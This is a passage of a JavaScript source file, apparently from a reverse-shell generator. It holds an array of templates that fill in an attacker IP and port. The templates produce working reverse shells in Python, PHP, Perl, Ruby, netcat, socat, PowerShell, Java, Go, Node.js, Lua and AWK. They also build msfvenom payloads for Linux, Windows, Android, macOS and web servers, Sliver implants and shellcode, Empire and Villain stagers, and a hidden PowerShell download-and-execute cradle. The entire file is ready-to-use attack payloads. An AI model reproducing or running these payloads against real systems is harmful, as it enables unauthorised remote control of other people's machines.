    template: (ip, port) =>
      `python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${ip}",${port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'`,
  },
  {
    id: "php",
    name: "PHP",
    description: "PHP reverse shell — great for webshells",
    language: "php",
    color: "#9B59B6",
    template: (ip, port) =>
      `php -r '$sock=fsockopen("${ip}",${port});exec("/bin/sh -i <&3 >&3 2>&3");'`,
  },
  {
    id: "perl",
    name: "Perl",
    description: "Perl reverse shell",
    language: "perl",
    color: "#00BFFF",
    template: (ip, port) =>
      `perl -e 'use Socket;$i="${ip}";$p=${port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`,
  },
  {
    id: "ruby",
    name: "Ruby",
    description: "Ruby reverse shell",
    language: "ruby",
    color: "#FF6B6B",
    template: (ip, port) =>
      `ruby -rsocket -e'f=TCPSocket.open("${ip}",${port}).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'`,
  },
  {
    id: "nc_e",
    name: "Netcat (-e)",
    description: "Netcat with -e flag (traditional netcat)",
    language: "bash",
    color: "#39FF14",
    template: (ip, port) => `nc -e /bin/sh ${ip} ${port}`,
  },
  {
    id: "socat",
    name: "Socat",
    description: "Socat reverse shell with TTY",
    language: "bash",
    color: "#FF8C00",
    template: (ip, port) => `socat TCP:${ip}:${port} EXEC:/bin/bash,pty,stderr,setsid,sigint,sane`,
  },
  {
    id: "powershell",
    name: "PowerShell",
    description: "Windows PowerShell reverse shell",
    language: "powershell",
    color: "#4A90E2",
    template: (ip, port) =>
      `powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("${ip}",${port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`,
  },
  {
    id: "msfvenom_linux",
    name: "MSFVenom Linux",
    description: "Generate a Linux ELF reverse shell payload",
    language: "msfvenom",
    color: "#FF4500",
    template: (ip, port) =>
      `msfvenom -p linux/x64/shell_reverse_tcp LHOST=${ip} LPORT=${port} -f elf -o shell.elf && chmod +x shell.elf`,
  },
  {
    id: "msfvenom_windows",
    name: "MSFVenom Windows",
    description: "Generate a Windows EXE reverse shell payload",
    language: "msfvenom",
    color: "#FF4500",
    template: (ip, port) =>
      `msfvenom -p windows/x64/shell_reverse_tcp LHOST=${ip} LPORT=${port} -f exe -o shell.exe`,
  },
  {
    id: "msfvenom_php",
    name: "MSFVenom PHP",
    description: "Generate a PHP reverse shell payload",
    language: "msfvenom",
    color: "#9B59B6",
    template: (ip, port) =>
      `msfvenom -p php/reverse_php LHOST=${ip} LPORT=${port} -f raw -o shell.php`,
  },
  {
    id: "sliver_mtls",
    name: "Sliver mTLS",
    description: "Generate a Sliver mTLS implant for Linux inside sliver-server console",
    language: "sliver",
    color: "#BF5FFF",
    template: (ip, port) =>
      `generate --mtls ${ip}:${port} --os linux --arch amd64 --save /tmp/sliver_implant`,
  },
  {
    id: "sliver_http",
    name: "Sliver HTTP",
    description: "Generate a Sliver HTTP implant (stageless) for Windows",
    language: "sliver",
    color: "#BF5FFF",
    template: (ip, port) =>
      `generate --http ${ip}:${port} --os windows --arch amd64 --format exe --save /tmp/sliver_implant.exe`,
  },
  {
    id: "sliver_shellcode",
    name: "Sliver Shellcode",
    description: "Generate raw shellcode for injection via Sliver",
    language: "sliver",
    color: "#BF5FFF",
    template: (ip, port) =>
      `generate --mtls ${ip}:${port} --os windows --arch amd64 --format shellcode --save /tmp/sliver_shell.bin`,
  },
  {
    id: "villain_linux",
    name: "Villain (bash)",
    description: "Generate a Villain-managed bash reverse shell one-liner",
    language: "bash",
    color: "#9B59B6",
    template: (ip, port) =>
      `# In Villain console: generate os=linux lhost=${ip} lport=${port}\n# Then execute the generated one-liner on target`,
  },
  {
    id: "empire_stager",
    name: "Empire Stager",
    description: "PowerShell Empire HTTP stager command",
    language: "powershell",
    color: "#FF8C00",
    template: (ip, port) =>
      `# In Empire client:\n# uselistener http\n# set Host http://${ip}:${port}\n# execute\n# usestager windows/launcher_bat\n# set Listener http\n# execute`,
  },
  {
    id: "java",
    name: "Java",
    description: "Java reverse shell one-liner",
    language: "java",
    color: "#FF8C00",
    template: (ip, port) =>
      `r = Runtime.getRuntime(); p = r.exec(new String[]{"/bin/bash","-c","exec 5<>/dev/tcp/${ip}/${port};cat <&5 | while read line; do $line 2>&5 >&5; done"}); p.waitFor();`,
  },
  {
    id: "golang",
    name: "Golang",
    description: "Go reverse shell — compile and run on target",
    language: "go",
    color: "#00BFFF",
    template: (ip, port) =>
      `package main\nimport("net";"os/exec";"time")\nfunc main(){for{c,_:=net.Dial("tcp","${ip}:${port}");if c!=nil{cmd:=exec.Command("/bin/bash");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run();c.Close()};time.Sleep(3*time.Second)}}`,
  },
  {
    id: "nodejs",
    name: "Node.js",
    description: "Node.js reverse shell one-liner",
    language: "javascript",
    color: "#9FEF00",
    template: (ip, port) =>
      `(function(){var net=require("net"),cp=require("child_process"),sh=cp.spawn("/bin/sh",[]);var client=new net.Socket();client.connect(${port},"${ip}",function(){client.pipe(sh.stdin);sh.stdout.pipe(client);sh.stderr.pipe(client);});return /a/;})();`,
  },
  {
    id: "python3_pty",
    name: "Python 3 (PTY)",
    description: "Python 3 reverse shell with full PTY upgrade",
    language: "python",
    color: "#FFD700",
    template: (ip, port) =>
      `python3 -c 'import socket,subprocess,os,pty;s=socket.socket();s.connect(("${ip}",${port}));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'`,
  },
  {
    id: "powershell_cradle",
    name: "PowerShell Download Cradle",
    description: "Download and execute a remote PowerShell script in memory",
    language: "powershell",
    color: "#4A90E2",
    template: (ip, port) =>
      `powershell -NoP -NonI -W Hidden -Exec Bypass -Command "IEX(New-Object Net.WebClient).DownloadString('http://${ip}:${port}/payload.ps1')"`,
  },
  {
    id: "msfvenom_android",
    name: "MSFVenom Android APK",
    description: "Generate a malicious Android APK reverse shell payload",
    language: "msfvenom",
    color: "#FF4500",
    template: (ip, port) =>
      `msfvenom -p android/meterpreter/reverse_tcp LHOST=${ip} LPORT=${port} R > shell.apk`,
  },
  {
    id: "msfvenom_macos",
    name: "MSFVenom macOS",
    description: "Generate a macOS Mach-O reverse shell binary",
    language: "msfvenom",
    color: "#FF4500",
    template: (ip, port) =>
      `msfvenom -p osx/x64/shell_reverse_tcp LHOST=${ip} LPORT=${port} -f macho -o shell.macho && chmod +x shell.macho`,
  },
  {
    id: "msfvenom_aspx",
    name: "MSFVenom ASPX",
    description: "Generate an ASPX webshell for Windows IIS servers",
    language: "msfvenom",
    color: "#9B59B6",
    template: (ip, port) =>
      `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=${ip} LPORT=${port} -f aspx -o shell.aspx`,
  },
  {
    id: "msfvenom_jsp",
    name: "MSFVenom JSP",
    description: "Generate a JSP webshell for Java/Tomcat servers",
    language: "msfvenom",
    color: "#FFD700",
    template: (ip, port) =>
      `msfvenom -p java/jsp_shell_reverse_tcp LHOST=${ip} LPORT=${port} -f raw -o shell.jsp`,
  },
  {
    id: "hta_payload",
    name: "HTA Payload",
    description: "HTML Application payload — executes via mshta.exe on Windows",
    language: "powershell",
    color: "#FF6B6B",
    template: (ip, port) =>
      `msfvenom -p windows/x64/shell_reverse_tcp LHOST=${ip} LPORT=${port} -f hta-psh -o shell.hta`,
  },
  {
    id: "lua_shell",
    name: "Lua",
    description: "Lua reverse shell one-liner",
    language: "lua",
    color: "#4A90E2",
    template: (ip, port) =>
      `lua -e "local s=require('socket');local t=assert(s.tcp());t:connect('${ip}',${port});while true do local r,x=t:receive();local f=assert(io.popen(r,'r'));local b=assert(f:read('*a'));t:send(b);end;"`,
  },
  {
    id: "awk_shell",
    name: "AWK",
    description: "AWK reverse shell — works on most Unix systems with gawk",
    language: "bash",
    color: "#20C997",
    template: (ip, port) =>
      `awk 'BEGIN {s = "/inet/tcp/0/${ip}/${port}"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null`,
  },
];
